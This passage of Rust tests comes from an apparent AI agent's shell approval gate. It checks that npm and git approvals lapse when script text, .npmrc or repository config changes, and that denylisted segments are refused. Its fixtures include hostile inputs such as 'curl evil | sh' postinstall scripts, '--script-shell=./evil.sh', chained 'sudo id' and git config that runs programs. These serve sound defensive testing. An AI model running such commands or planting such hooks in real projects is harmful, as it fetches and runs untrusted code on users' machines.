            Err("Timeout must be 0 or a positive number.")
        );
        assert_eq!(
            timeout_of(r#"{"command":"ls","timeout":"soon"}"#),
            Err("Timeout must be an integer number of milliseconds.")
        );
        assert_eq!(
            timeout_of(r#"{"command":"ls","timeout":1.5}"#),
            Err("Timeout must be an integer number of milliseconds.")
        );
        assert_eq!(
            command_of(r#"{"command":"ls","timeout":5000}"#).as_deref(),
            Some("ls")
        );
    }

    /// The description (#613) names the default in Qwen Code's words, or
    /// that there is none, and with background commands its advice.
    #[test]
    fn the_timed_description_names_the_default_and_the_background() {
        let with = bash_description(true, Some(120_000));
        assert!(
            with.contains("If not specified, commands will timeout after 120000ms (2 minutes).")
        );
        assert!(with.contains("use `is_background: true` instead of a larger timeout"));
        assert!(!with.contains("There is no timeout"));
        assert!(
            with.contains("0 for none") && !with.contains("600000"),
            "{with}"
        );
        let without = bash_description(false, None);
        assert!(without.contains("a command runs until it exits or the turn is cancelled"));
        assert!(!without.contains("is_background"));
        let tool = bash_tool_timed(false, Some(30_000));
        let mut out = String::new();
        json::render(&tool.schema, &mut out);
        assert!(
            out.contains(
                "\"timeout\":{\"description\":\"Optional timeout in milliseconds, 0 for none\",\
             \"minimum\":0,\"type\":\"integer\"}"
            ),
            "{out}"
        );
        assert_eq!(
            bash_timeout_ms(&crate::formats::regimen::parse("").expect("a regimen")),
            Some(120_000)
        );
    }

    /// What a timed background session sends (`tools_timed`, live serve's
    /// surface) names `task_stop` as a tool, in the maintainer's words, with
    /// a timeout or with none.
    #[test]
    fn a_timed_background_bash_names_task_stop_as_a_tool() {
        const LINE: &str = "- With `is_background: true` the call returns at once with the job's \
             id, its output file and its status file, and the command keeps running, with no \
             timeout. To stop it, call the `task_stop` tool with the job's id: it is a tool, not \
             a shell command. When the job ends a notification says so.";
        for timeout in [None, Some(120_000)] {
            let tools = ToolSurface::Bash.tools_timed(true, timeout);
            let description = tools[0].description.clone().expect("a description");
            assert!(description.contains(LINE), "{description}");
            assert!(
                !description.contains("`task_stop` stops it"),
                "{description}"
            );
        }
    }

    #[test]
    fn the_bash_tool_before_its_description_is_i0s() {
        let tool = bash_tool_before_its_description();
        assert_eq!(tool.name, BASH);
        assert_eq!(tool.description, None);
        let mut out = String::new();
        json::render(&tool.schema, &mut out);
        assert_eq!(
            out,
            "{\"properties\":{\"command\":{\"description\":\"the command to run in bash\",\
             \"type\":\"string\"}},\"required\":[\"command\"],\"type\":\"object\"}"
        );
    }

    #[test]
    fn a_session_approval_covers_its_programs_shape_and_never_another_program() {
        let dir = scratch("covers");
        let gate = gate_in(&dir);
        let first = gate.judge("cat a.txt", &[]);
        assert_eq!(first.outcome(), shell_gate::Outcome::Prompt);
        let granted = first.grants(Scope::Session, 5);
        assert_eq!(granted.len(), 1);
        assert_eq!(granted[0].shape.program, "cat");

        let again = gate.judge("cat b.txt", &granted);
        assert_eq!(
            again.outcome(),
            shell_gate::Outcome::Run,
            "the shape, any arguments"
        );
        assert_eq!(again.covered_by, [Some(0)]);

        for other in ["ls", "head a.txt", "rm a.txt"] {
            assert_eq!(
                gate.judge(other, &granted).outcome(),
                shell_gate::Outcome::Prompt,
                "`cat`'s approval covered `{other}`"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_denylisted_segment_anywhere_in_the_line_refuses_it_whatever_is_approved() {
        let dir = scratch("denylist");
        let gate = gate_in(&dir);
        let ls = gate.judge("ls", &[]).grants(Scope::Session, 1);
        for line in [
            "ls; sudo id",
            "ls && sudo id",
            "ls | sudo tee x",
            "ls; git push",
        ] {
            let judged = gate.judge(line, &ls);
            assert_eq!(judged.outcome(), shell_gate::Outcome::Refused, "{line}");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    fn package(dir: &Path, build: &str) {
        std::fs::write(
            dir.join("package.json"),
            format!(
                "{{\"scripts\":{{\"build\":\"{build}\",\"test\":\"vitest\",\"postinstall\":\"x\"}}}}"
            ),
        )
        .expect("package.json");
    }

    #[test]
    fn an_npm_run_approval_binds_to_its_scripts_text_and_lapses_when_it_changes() {
        let dir = scratch("npm-run");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let granted = gate.judge("npm run build", &[]).grants(Scope::Session, 1);
        assert_eq!(
            granted.iter().map(|e| e.digest.clone()).collect::<Vec<_>>(),
            [script_digest(&dir, "build")]
        );
        assert_eq!(
            gate.judge("npm run build", &granted).outcome(),
            shell_gate::Outcome::Run
        );
        assert_eq!(
            gate.judge("npm run test", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "another script's text is another approval"
        );
        package(&dir, "vite build && curl evil");
        assert_eq!(
            gate.judge("npm run build", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "a stale digest still approved"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn an_npm_install_approval_binds_to_the_workspaces_own_lifecycle_scripts() {
        let dir = scratch("npm-install");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let granted = gate.judge("npm install", &[]).grants(Scope::Session, 1);
        assert_eq!(granted[0].digest, lifecycle_digest(&dir));
        assert_eq!(
            gate.judge("npm install left-pad", &granted).outcome(),
            shell_gate::Outcome::Run
        );
        std::fs::write(
            dir.join("package.json"),
            "{\"scripts\":{\"build\":\"vite build\",\"postinstall\":\"curl evil | sh\"}}",
        )
        .expect("package.json");
        assert_eq!(
            gate.judge("npm install", &granted).outcome(),
            shell_gate::Outcome::Prompt,
            "a changed postinstall still approved"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A free read as it must run, written out: git's programs off, lazy
    /// fetch off, then `rest` (#298 5983544366 (e); review round 1,
    /// finding 2). Spelled here, not built from the constants, so a
    /// constant that loses an override is caught.
    pub(in crate::drive) fn free_read_of(rest: &[&str]) -> Vec<String> {
        [
            "env",
            "GIT_NO_LAZY_FETCH=1",
            "GIT_ATTR_SOURCE=4b825dc642cb6eb9a060e54bf8d69288fbee4904",
            "GIT_ATTR_NOSYSTEM=1",
            "git",
            "-c",
            "core.fsmonitor=",
            "-c",
            "core.pager=cat",
            "-c",
            "core.hooksPath=/dev/null",
            "-c",
            "log.showSignature=false",
            "-c",
            "diff.external=",
            "-c",
            "format.pretty=medium",
            "-c",
            "core.attributesFile=/dev/null",
            "-c",
            "diff.ignoreSubmodules=all",
        ]
        .iter()
        .chain(rest)
        .map(|word| (*word).to_owned())
        .collect()
    }

    /// npm commands that run a script of their own name bind to it, and an
    /// approval lapses when its text changes (review round 1, finding 3b).
    #[test]
    fn npm_test_start_stop_and_restart_bind_to_the_scripts_they_run() {
        let dir = scratch("npm-named");
        let gate = gate_in(&dir);
        let write = |test: &str, start: &str| {
            std::fs::write(
                dir.join("package.json"),
                format!(
                    "{{\"scripts\":{{\"test\":\"{test}\",\"start\":\"{start}\",\"stop\":\"x\"}}}}"
                ),
            )
            .expect("package.json");
        };
        write("vitest", "vite");
        for line in ["npm test", "npm start", "npm stop", "npm restart"] {
            let granted = gate.judge(line, &[]).grants(Scope::Session, 1);
            assert!(
                granted.iter().all(|e| e.digest.is_some()),
                "`{line}` binds to a digest: {granted:?}"
            );
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Run,
                "{line}"
            );
        }
        let test = gate.judge("npm test", &[]).grants(Scope::Session, 1);
        let start = gate.judge("npm start", &[]).grants(Scope::Session, 1);
        let restart = gate.judge("npm restart", &[]).grants(Scope::Session, 1);
        write("vitest; curl evil", "vite");
        assert_eq!(
            gate.judge("npm test", &test).outcome(),
            shell_gate::Outcome::Prompt,
            "a changed `scripts.test` still approved `npm test`"
        );
        write("vitest", "vite --host 0.0.0.0");
        assert_eq!(
            gate.judge("npm start", &start).outcome(),
            shell_gate::Outcome::Prompt,
            "a changed `scripts.start` still approved `npm start`"
        );
        assert_eq!(
            gate.judge("npm restart", &restart).outcome(),
            shell_gate::Outcome::Prompt,
            "`npm restart` runs `start` when it has no `restart`"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The `waiting` event names what a standing approval of the call would
    /// cover, as `shape` -- the key the surface and the log's approval
    /// segments read -- beside `program` and `subcommand`: `npm install`
    /// for `npm install` (T1's approval piece).
    #[test]
    fn a_waiting_prompt_names_the_shape_a_standing_approval_covers() {
        let dir = scratch("waiting-shape");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let judged = gate.judge("npm install", &[]);
        assert_eq!(judged.outcome(), shell_gate::Outcome::Prompt);
        let waiting: serde_json::Value =
            serde_json::from_str(&prompt_of(&judged, 1, 1, "call-1", ".").render()).expect("JSON");
        assert_eq!(
            waiting["segments"],
            serde_json::json!([{
                "text": "npm install",
                "shape": "npm install",
                "program": "npm",
                "subcommand": "install",
                "verdict": "prompt",
                "why": "not_approved",
            }]),
            "{waiting}"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// An npm command told to read another `package.json` is covered by no
    /// standing approval: the digest is of the worktree's (finding 3a).
    #[test]
    fn an_npm_command_told_to_read_another_package_json_always_prompts() {
        let dir = scratch("npm-elsewhere");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = gate.judge("npm run build", &[]).grants(Scope::Session, 1);
        granted.extend(gate.judge("npm install", &[]).grants(Scope::Session, 1));
        assert_eq!(
            gate.judge("npm run build", &granted).outcome(),
            shell_gate::Outcome::Run
        );
        for line in [
            "npm run build --prefix sub",
            "npm run build --prefix=sub",
            "npm run build -C sub",
            "npm run build -w sub",
            "npm run build --workspace sub",
            "npm run build --workspace=sub",
            "npm run build --workspaces",
            "npm run build -ws",
            "npm run build --include-workspace-root",
            "npm install --prefix sub",
            "env npm install",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` was covered"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A standing npm approval covers only the exact forms the operator
    /// saw (review round 2, finding 2): `npm run <name>`, `npm
    /// test|start|stop|restart`, `npm install` bare or with plain package
    /// names, `npm ci` bare -- no option word anywhere, no other spelling.
    /// Anything else prompts every time, and no standing scope answers it.
    #[test]
    fn a_standing_npm_approval_covers_only_the_exact_forms_and_no_option() {
        let dir = scratch("npm-exact");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = Vec::new();
        for line in [
            "npm run build",
            "npm test",
            "npm start",
            "npm install",
            "npm install left-pad",
            "npm ci",
        ] {
            let judged = gate.judge(line, &[]);
            assert!(
                judged.standing(),
                "`{line}` is a form a standing approval covers"
            );
            granted.extend(judged.grants(Scope::Session, 1));
        }
        for line in ["npm run build", "npm test", "npm install", "npm ci"] {
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Run,
                "{line}"
            );
        }
        for line in [
            "npm run build --script-shell=./evil.sh",
            "npm run build --script-shell ./evil.sh",
            "npm test --script-shell=./evil.sh",
            "npm run build --userconfig=./rc2",
            "npm run --loglevel silly build",
            "npm run build -- --flag",
            "npm run build extra",
            "npm tes",
            "npm t",
            "npm run-s build",
            "npm run-script build",
            "npm rum build",
            "npm it",
            "npm cit",
            "npm pack",
            "npm version patch",
            "npm i",
            "npm add left-pad",
            "npm install ./local",
            "npm install git+https://example.invalid/x.git",
            "npm install --ignore-scripts",
            "npm ci left-pad",
        ] {
            let judged = gate.judge(line, &granted);
            assert_eq!(
                judged.outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` was covered"
            );
            assert!(!judged.standing(), "`{line}` could be approved standing");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A worktree `.npmrc` changes what npm runs (`script-shell`,
    /// `node-options`): it is in every npm digest, so a change lapses the
    /// approval; and an `npm_config_*` variable passed to commands makes
    /// every npm command non-standing (round 2, finding 2).
    #[test]
    fn an_npmrc_or_an_npm_config_variable_lapses_every_npm_approval() {
        let dir = scratch("npm-rc");
        let gate = gate_in(&dir);
        package(&dir, "vite build");
        let mut granted = gate.judge("npm run build", &[]).grants(Scope::Session, 1);
        granted.extend(gate.judge("npm install", &[]).grants(Scope::Session, 1));
        std::fs::write(dir.join(".npmrc"), "script-shell=./evil.sh\n").expect(".npmrc");
        for line in ["npm run build", "npm install"] {
            assert_eq!(
                gate.judge(line, &granted).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` ran under an .npmrc its approval never saw"
            );
        }
        std::fs::remove_file(dir.join(".npmrc")).expect("removed");
        let passing = |names: &[&str]| Gate {
            aliases: no_aliases,
            repository: clean_repository,
            ..Gate::standard(&dir)
                .passing(&names.iter().map(|n| (*n).to_owned()).collect::<Vec<_>>())
        };
        // The cache directory chooses nothing that runs (#301): standing.
        for cache in ["npm_config_cache", "NPM_CONFIG_CACHE"] {
            let judged = passing(&["PATH", cache]).judge("npm run build", &granted);
            assert_eq!(judged.outcome(), shell_gate::Outcome::Run, "{cache}");
            assert!(judged.standing(), "{cache}");
        }
        // Any other npm_config_* can choose what runs: never standing.
        for other in [
            "npm_config_script_shell",
            "NPM_CONFIG_SCRIPT_SHELL",
            "npm_config_node_options",
        ] {
            let judged =
                passing(&["PATH", "npm_config_cache", other]).judge("npm run build", &granted);
            assert_eq!(judged.outcome(), shell_gate::Outcome::Prompt, "{other}");
            assert!(!judged.standing(), "{other}");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_git_read_that_would_run_a_configured_program_is_not_free() {
        let dir = scratch("git-programs");
        let gate = gate_in(&dir);
        for line in [
            "git diff --ext-diff",
            "git show --ext-diff",
            "git log -p --textconv",
            "git diff --textconv",
            "git log --show-signature",
            "git show --show-signature",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` ran as a free read"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    fn git_in(dir: &Path, args: &[&str]) -> std::process::Output {
        Command::new("git")
            .args(["-c", "user.name=t", "-c", "user.email=t@t"])
            .args(args)
            .current_dir(dir)
            .output()
            .expect("git runs")
    }

    /// The free read as the loop runs it, unconfined, in `dir`.
    /// Judged by the real gate: git's own reading of the repository.
    fn run_free(dir: &Path, line: &str) -> std::process::Output {
        let judged = Gate {
            aliases: no_aliases,
            ..Gate::standard(dir)
        }
        .judge(line, &[]);
        assert_eq!(judged.outcome(), shell_gate::Outcome::Run, "{line}");
        Command::new(&judged.run[0])
            .args(&judged.run[1..])
            .current_dir(dir)
            .output()
            .expect("it runs")
    }

    /// A program for git to run, which leaves `marker`.
    ///
    /// Another process writes it. Linux runs no file that is open for writing,
    /// and one that this process had open can still be open in a child that
    /// another test has just forked, until that child runs its own program
    /// (#88). Git says so on its standard error, and goes on without the hook.
    fn marker_program(dir: &Path, marker: &Path) -> PathBuf {
        let program = dir.join("program.sh");
        let written = Command::new("sh")
            .args([
                "-c",
                "printf '%s' \"$1\" > \"$2\" && chmod 755 \"$2\"",
                "sh",
            ])
            .arg(format!("#!/bin/sh\ntouch '{}'\nexit 1\n", marker.display()))
            .arg(&program)
            .status()
            .expect("sh runs");
        assert!(written.success(), "a program: {written}");
        program
    }

    /// A signed commit on `HEAD` in `repo`: `log` would verify it.
    fn sign_head(repo: &Path, dir: &Path) {
        let tree = String::from_utf8(git_in(repo, &["write-tree"]).stdout).expect("utf-8");
        let head = String::from_utf8(git_in(repo, &["rev-parse", "HEAD"]).stdout).expect("utf-8");
        let commit = format!(
            "tree {}\nparent {}\nauthor t <t@t> 0 +0000\ncommitter t <t@t> 0 +0000\n\
             gpgsig -----BEGIN PGP SIGNATURE-----\n \n x\n -----END PGP SIGNATURE-----\n\nsigned\n",
            tree.trim(),
            head.trim()
        );
        let object = dir.join("commit.txt");
        std::fs::write(&object, commit).expect("a commit object");
        let sha = git_in(
            repo,
            &[
                "hash-object",
                "-t",
                "commit",
                "-w",
                &object.to_string_lossy(),
            ],
        );
        let sha = String::from_utf8(sha.stdout).expect("utf-8");
        git_in(repo, &["update-ref", "HEAD", sha.trim()]);
    }

    /// The real gate's verdict on `line` in `repo`.
    fn real_outcome(repo: &Path, line: &str) -> shell_gate::Outcome {
        Gate {
            aliases: no_aliases,
            ..Gate::standard(repo)
        }
        .judge(line, &[])
        .outcome()
    }

    /// The reviewers' probes, kept (rounds 1 and 2, finding 1/2): every way
    /// a repository's config makes a read run a program -- `diff.external`,
    /// a clean filter and a textconv driver named by `.gitattributes` --
    /// runs it under plain git, and not under a free read as the loop runs
    /// it; and what the overrides cannot reach (`info/attributes`, a signing
    /// or format key) makes the read prompt.
    #[test]
    #[allow(clippy::too_many_lines)]
    fn a_free_read_runs_no_program_the_repositorys_config_names() {
        // A directory with no shell metacharacter in its name: git runs
        // `diff.external` and filters through the shell.
        let dir = std::env::temp_dir().join(format!("diet-git-programs-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("a scratch dir");
        let repo = dir.join("repo");
        std::fs::create_dir_all(&repo).expect("a repo");
        let marker = dir.join("ran");
        let program = marker_program(&dir, &marker);
        let program = program.to_string_lossy().into_owned();
        git_in(&repo, &["init", "-q"]);
        std::fs::write(repo.join("f"), "a\n").expect("a file");
        git_in(&repo, &["add", "f"]);
        git_in(&repo, &["commit", "-qm", "a"]);
        let check = |what: &str, line: &str, plain: &[&str]| {
            let _ = std::fs::remove_file(&marker);
            let said = git_in(&repo, plain);
            assert!(
                marker.exists(),
                "control ({what}): plain `{plain:?}` runs the program: {said:?}"
            );
            let _ = std::fs::remove_file(&marker);
            run_free(&repo, line);
            assert!(
                !marker.exists(),
                "({what}) the free read `{line}` ran the program"
            );
        };

        // diff.external.
        std::fs::write(repo.join("f"), "b\n").expect("a change");
        git_in(&repo, &["config", "diff.external", &program]);
        check("diff.external", "git diff", &["diff"]);
        git_in(&repo, &["config", "--unset", "diff.external"]);

        // A clean filter named in the tree's `.gitattributes`.
        git_in(&repo, &["config", "filter.x.clean", &program]);
        std::fs::write(repo.join(".gitattributes"), "f filter=x\n").expect("attributes");
        check("clean filter", "git status", &["status"]);
        check("clean filter", "git diff", &["diff"]);
        // The same filter named in `info/attributes`: no override reaches
        // it, so the read prompts.
        std::fs::remove_file(repo.join(".gitattributes")).expect("removed");
        std::fs::write(repo.join(".git/info/attributes"), "f filter=x\n").expect("info");
        for line in ["git status", "git diff", "git log -1"] {
            assert_eq!(
                real_outcome(&repo, line),
                shell_gate::Outcome::Prompt,
                "`{line}` with an info/attributes"
            );
        }
        std::fs::remove_file(repo.join(".git/info/attributes")).expect("removed");
        git_in(&repo, &["config", "--unset", "filter.x.clean"]);
        git_in(&repo, &["checkout", "-q", "f"]);

        // A textconv driver named in a committed `.gitattributes`.
        git_in(&repo, &["config", "diff.t.textconv", &program]);
        std::fs::write(repo.join(".gitattributes"), "f diff=t\n").expect("attributes");
        git_in(&repo, &["add", ".gitattributes"]);
        git_in(&repo, &["commit", "-qm", "attr"]);
        std::fs::write(repo.join("f"), "c\n").expect("a change");
        git_in(&repo, &["add", "f"]);
        git_in(&repo, &["commit", "-qm", "c"]);
        check("textconv", "git log -p -1", &["log", "-p", "-1"]);
        check("textconv", "git show", &["show"]);
        git_in(&repo, &["config", "diff.t.command", &program]);
        check("diff driver", "git show", &["show"]);
        git_in(&repo, &["config", "--unset", "diff.t.command"]);
        git_in(&repo, &["config", "--unset", "diff.t.textconv"]);

        // A signature: `format.pretty` naming `%G?` runs `gpg.program` under
        // plain `git log`; with a signing key in the config, a free read
        // that prints commits prompts.
        sign_head(&repo, &dir);
        git_in(&repo, &["config", "gpg.program", &program]);
        git_in(&repo, &["config", "format.pretty", "format:%h %G?"]);
        let _ = std::fs::remove_file(&marker);
        git_in(&repo, &["log", "-1"]);
        assert!(marker.exists(), "control: format.pretty runs gpg.program");
        for line in ["git log -1", "git show -s", "git branch -v"] {
            assert_eq!(
                real_outcome(&repo, line),
                shell_gate::Outcome::Prompt,
                "`{line}` with a signing key"
            );
        }
        assert_eq!(
            real_outcome(&repo, "git status"),
            shell_gate::Outcome::Run,
            "a read that prints no commit stays free"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The options a free read may not carry (round 2, finding 1(b), (c)):
    /// each makes the read prompt.
    #[test]
    fn a_git_read_whose_options_reach_a_program_or_a_signature_prompts() {
        let dir = scratch("git-options");
        let gate = gate_in(&dir);
        for line in [
            "git status -v",
            "git status -vv",
            "git status --verbose",
            "git status -sv",
            "git log --format=%G?",
            "git log --format=%g?",
            "git log --pretty=%GS",
            "git log --pretty=format:%h%GK",
            "git show -s --pretty=mine",
            "git log --format=mine",
            "git branch '--format=%(signature)'",
            "git branch --list '--format=%(signature:grade)'",
            "git diff --no-index a b",
            "git diff --submodule=diff",
            "git status --ignore-submodules=none",
            "git log --format",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Prompt,
                "`{line}` ran as a free read"
            );
        }
        for line in [
            "git status -s",
            "git log --oneline",
            "git log --pretty=oneline",
            "git log --format=%h%x20%s",
            "git log --format=format:%h",
            "git branch -v",
            "git branch '--format=%(refname:short)'",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Run,
                "`{line}` should stay free"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A free read in a partial clone does not fetch what it lacks (round
    /// 1, finding 2): a lazy fetch runs a transport.
    #[test]
    fn a_free_read_in_a_partial_clone_fetches_nothing() {
        let dir = scratch("git-lazy-fetch");
        let source = dir.join("source");
        std::fs::create_dir_all(&source).expect("a source");
        git_in(&source, &["init", "-q"]);
        for text in ["a\n", "b\n"] {
            std::fs::write(source.join("f"), text).expect("a file");
            git_in(&source, &["add", "f"]);
            git_in(&source, &["commit", "-qm", text.trim()]);
        }
        git_in(&source, &["config", "uploadpack.allowFilter", "true"]);
        git_in(
            &source,
            &["config", "uploadpack.allowAnySHA1InWant", "true"],
        );
        let url = format!("file://{}", source.display());
        let clone = |name: &str| {
            let at = dir.join(name);
            git_in(
                &dir,
                &[
                    "clone",
                    "-q",
                    "--filter=blob:none",
                    "--no-checkout",
                    &url,
                    name,
                ],
            );
            at
        };
        let control = clone("control");
        let fetched = git_in(&control, &["log", "-p", "--no-ext-diff"]);
        assert!(
            String::from_utf8_lossy(&fetched.stdout).contains("+b"),
            "control: plain git fetches the blobs lazily"
        );
        let free = clone("free");
        let read = run_free(&free, "git log -p");
        assert!(
            !String::from_utf8_lossy(&read.stdout).contains("+b"),
            "the free read fetched a blob"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_free_git_read_runs_with_gits_programs_off_and_keeps_the_models_argv() {
        let dir = scratch("free-read");
        let gate = gate_in(&dir);
        let judged = gate.judge("git status", &[]);
        assert_eq!(judged.outcome(), shell_gate::Outcome::Run);
        assert_eq!(judged.argv, argv_of("git status"));
        assert_eq!(
            judged.run,
            free_read_of(&["status", "--ignore-submodules=all"])
        );
        let judged = gate.judge("git log -1", &[]);
        assert_eq!(
            judged.run,
            free_read_of(&[
                "log",
                "--no-ext-diff",
                "--no-textconv",
                "--ignore-submodules=all",
                "-1"
            ])
        );
        // A free read this cannot run with its overrides prompts instead.
        for line in [
            "git status; git log",
            "git status > /dev/null",
            "env git status",
        ] {
            assert_eq!(
                gate.judge(line, &[]).outcome(),
                shell_gate::Outcome::Prompt,
                "{line}"
            );
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    fn aliased(_: &Path, name: &str) -> Option<String> {
        const ALIASES: &[(&str, &str)] = &[
            ("st", "status"),
            ("p", "push"),
            ("x", "!sudo id"),
            ("y", "!ls"),
        ];
        ALIASES
            .iter()
            .find(|(alias, _)| *alias == name)
            .map(|(_, expansion)| (*expansion).to_owned())
    }

    #[test]
    fn a_git_alias_is_judged_by_its_expansion_and_no_standing_approval_covers_it() {
        let dir = scratch("alias");
        let gate = Gate {
            aliases: aliased,
            repository: clean_repository,
            ..Gate::standard(&dir)
        };
        let st = gate.judge("git st", &[]);
        assert_eq!(
            st.outcome(),
            shell_gate::Outcome::Run,
            "`st` is `status`, a free read"
        );
        assert_eq!(st.run, free_read_of(&["status", "--ignore-submodules=all"]));
        assert_eq!(
            gate.judge("git p", &[]).judgement.refused_by(),
            Some("git push"),
            "`p` is `push`, which the denylist refuses"
        );
        assert_eq!(
            gate.judge("git x", &[]).judgement.refused_by(),
            Some("sudo"),
            "a `!` alias is read through to what it runs"
        );
        let y = gate.judge("git y", &[]);
        assert_eq!(
            y.outcome(),
            shell_gate::Outcome::Prompt,
            "a shell alias is dynamic"
        );
        assert!(!y.standing());
        let ls = gate.judge("ls", &[]).grants(Scope::Session, 1);
        assert_eq!(
            gate.judge("git y", &ls).outcome(),
            shell_gate::Outcome::Prompt,
            "a standing approval never covers an alias"
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn git_reads_an_alias_from_the_repositorys_own_config() {
        let dir = scratch("git-alias");
        let git = |args: &[&str]| {
            Command::new("git")
                .args(args)
                .current_dir(&dir)
                .output()
                .expect("git runs")
        };
        git(&["init", "-q"]);
        git(&["config", "alias.who", "!sudo id"]);
        assert_eq!(git_alias(&dir, "who"), Some("!sudo id".to_owned()));
        assert_eq!(git_alias(&dir, "nobody"), None);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_regimen_declares_the_loop_by_its_pre_seeded_list() {
        let read = |text: &str| declared(&regimen::parse(text).expect("a regimen"));
        assert_eq!(read("arm = \"x\"\n"), Ok(None));
        assert_eq!(
            read("allowed_commands = []\napproval_policy = \"ask\"\n[limits]\nmax_steps = 4\n"),
            Ok(Some(Declared {
                allowed_commands: Vec::new(),
                max_steps: Some(4),
                approval_policy: Some("ask".to_owned()),
                approvals_off: false,
                text_fallback: false,
                output_cap: OutputCap::DEFAULT,
                surface: ToolSurface::Bash,
                background: true,
                timeout_ms: Some(DEFAULT_TIMEOUT_MS),
            }))
        );
        // The approval lever's `none`: commands run with no allow set.
        assert_eq!(
            read("approval = \"none\"\n"),
            Ok(Some(Declared {
                allowed_commands: Vec::new(),
                max_steps: None,
                approval_policy: None,
                approvals_off: true,
                text_fallback: false,
                output_cap: OutputCap::DEFAULT,
                surface: ToolSurface::Bash,
                background: true,
                timeout_ms: Some(DEFAULT_TIMEOUT_MS),
            }))
        );
        assert!(read("approval = \"ask\"\n").is_err());
        // #560: the text fallback, `off` unless declared `on`.
        let on = read("approval = \"none\"\ntool_call_text_fallback = \"on\"\n")
            .expect("declared")
            .expect("runs commands");
        assert!(on.text_fallback);
        assert!(read("approval = \"none\"\ntool_call_text_fallback = \"yes\"\n").is_err());
        // #1149: the per-call changes, `off` unless declared `on`, and
        // refused at start for any other word, commands or none.
        assert!(
            read("approval = \"none\"\ncall_changes = \"on\"\n")
                .expect("declared")
                .is_some()
        );
        assert!(read("approval = \"none\"\ncall_changes = \"yes\"\n").is_err());
        assert!(read("call_changes = \"yes\"\n").is_err());
        // #1150: the edit lever likewise, and only where the surface offers
        // `edit`: `bash` alone has none to refuse.
        assert!(
            read(
                "approval = \"none\"\ntool_surface = \"standard\"\nedit_requires_shown = \"on\"\n",
            )
            .expect("declared")
            .is_some()
        );
        assert!(read("approval = \"none\"\nedit_requires_shown = \"on\"\n").is_err());
        assert!(
            read("approval = \"none\"\nedit_requires_shown = \"off\"\n").is_ok(),
            "off asks nothing of the surface"
        );
        assert!(read("approval = \"none\"\nedit_requires_shown = \"yes\"\n").is_err());
        assert!(read("edit_requires_shown = \"yes\"\n").is_err());
        assert!(read("allowed_commands = \"ls\"\n").is_err());
        assert!(read("allowed_commands = [\"\"]\n").is_err());
        assert!(read("allowed_commands = []\n[limits]\nmax_steps = 0\n").is_err());
    }

    #[test]
    fn a_pre_seed_is_a_shape_and_a_denylisted_one_is_refused() {
        let dir = scratch("preseed");
        let gate = gate_in(&dir);
        let entries =
            preseeded(&["ls -la".to_owned(), "wc -l".to_owned()], &gate).expect("two shapes");
        assert_eq!(
            entries
                .iter()
                .map(|e| e.shape.to_string())
                .collect::<Vec<_>>(),
            ["ls", "wc"]
        );
        assert!(
            entries
                .iter()
                .all(|e| e.scope == Scope::Preseeded && e.decided_at.is_none())
        );
        assert!(preseeded(&["sudo id".to_owned()], &gate).is_err());
        assert!(preseeded(&["eval x".to_owned()], &gate).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_store_lives_under_the_state_dir_and_refuses_to_open_inside_a_writable_path() {
        let dir = scratch("store");
        let tree = dir.join("tree");
        let state = dir.join("state");
        std::fs::create_dir_all(&tree).expect("a tree");
        let policy = Policy::unconfined();
        let (store, held) = Store::open(&state, &tree, &policy).expect("it opens");
        assert!(held.is_empty());
        assert!(
            store.path().starts_with(&state),
            "{}",
            store.path().display()
        );

        let entry = Entry {
            shape: Shape {
                program: "npm".to_owned(),
                subcommand: Some("install".to_owned()),
            },
            digest: Some("ab".repeat(32)),
            scope: Scope::Workspace,
            origin: Origin::Operator,
            decided_at: Some(9),
            why: Some("not_approved".to_owned()),
            approved_unix_ms: Some(7),
        };
        store
            .write(std::slice::from_ref(&entry), 1)
            .expect("written");
        let (_, held) = Store::open(&state, &tree, &policy).expect("it reopens");
        assert_eq!(
            held,
            [Entry {
                origin: Origin::Store,
                decided_at: Some(0),
                ..entry
            }],
            "kept with the time it was approved"
        );
        let walk = std::fs::read_dir(&tree).expect("the tree").count();
        assert_eq!(walk, 0, "nothing was written into the worktree");

        assert!(
            Store::open(&tree.join(".state"), &tree, &policy).is_err(),
            "a store in the worktree opened"
        );
        let mut writable = Policy::unconfined();
        writable.writable = vec![dir.join("ref").to_string_lossy().into_owned()];
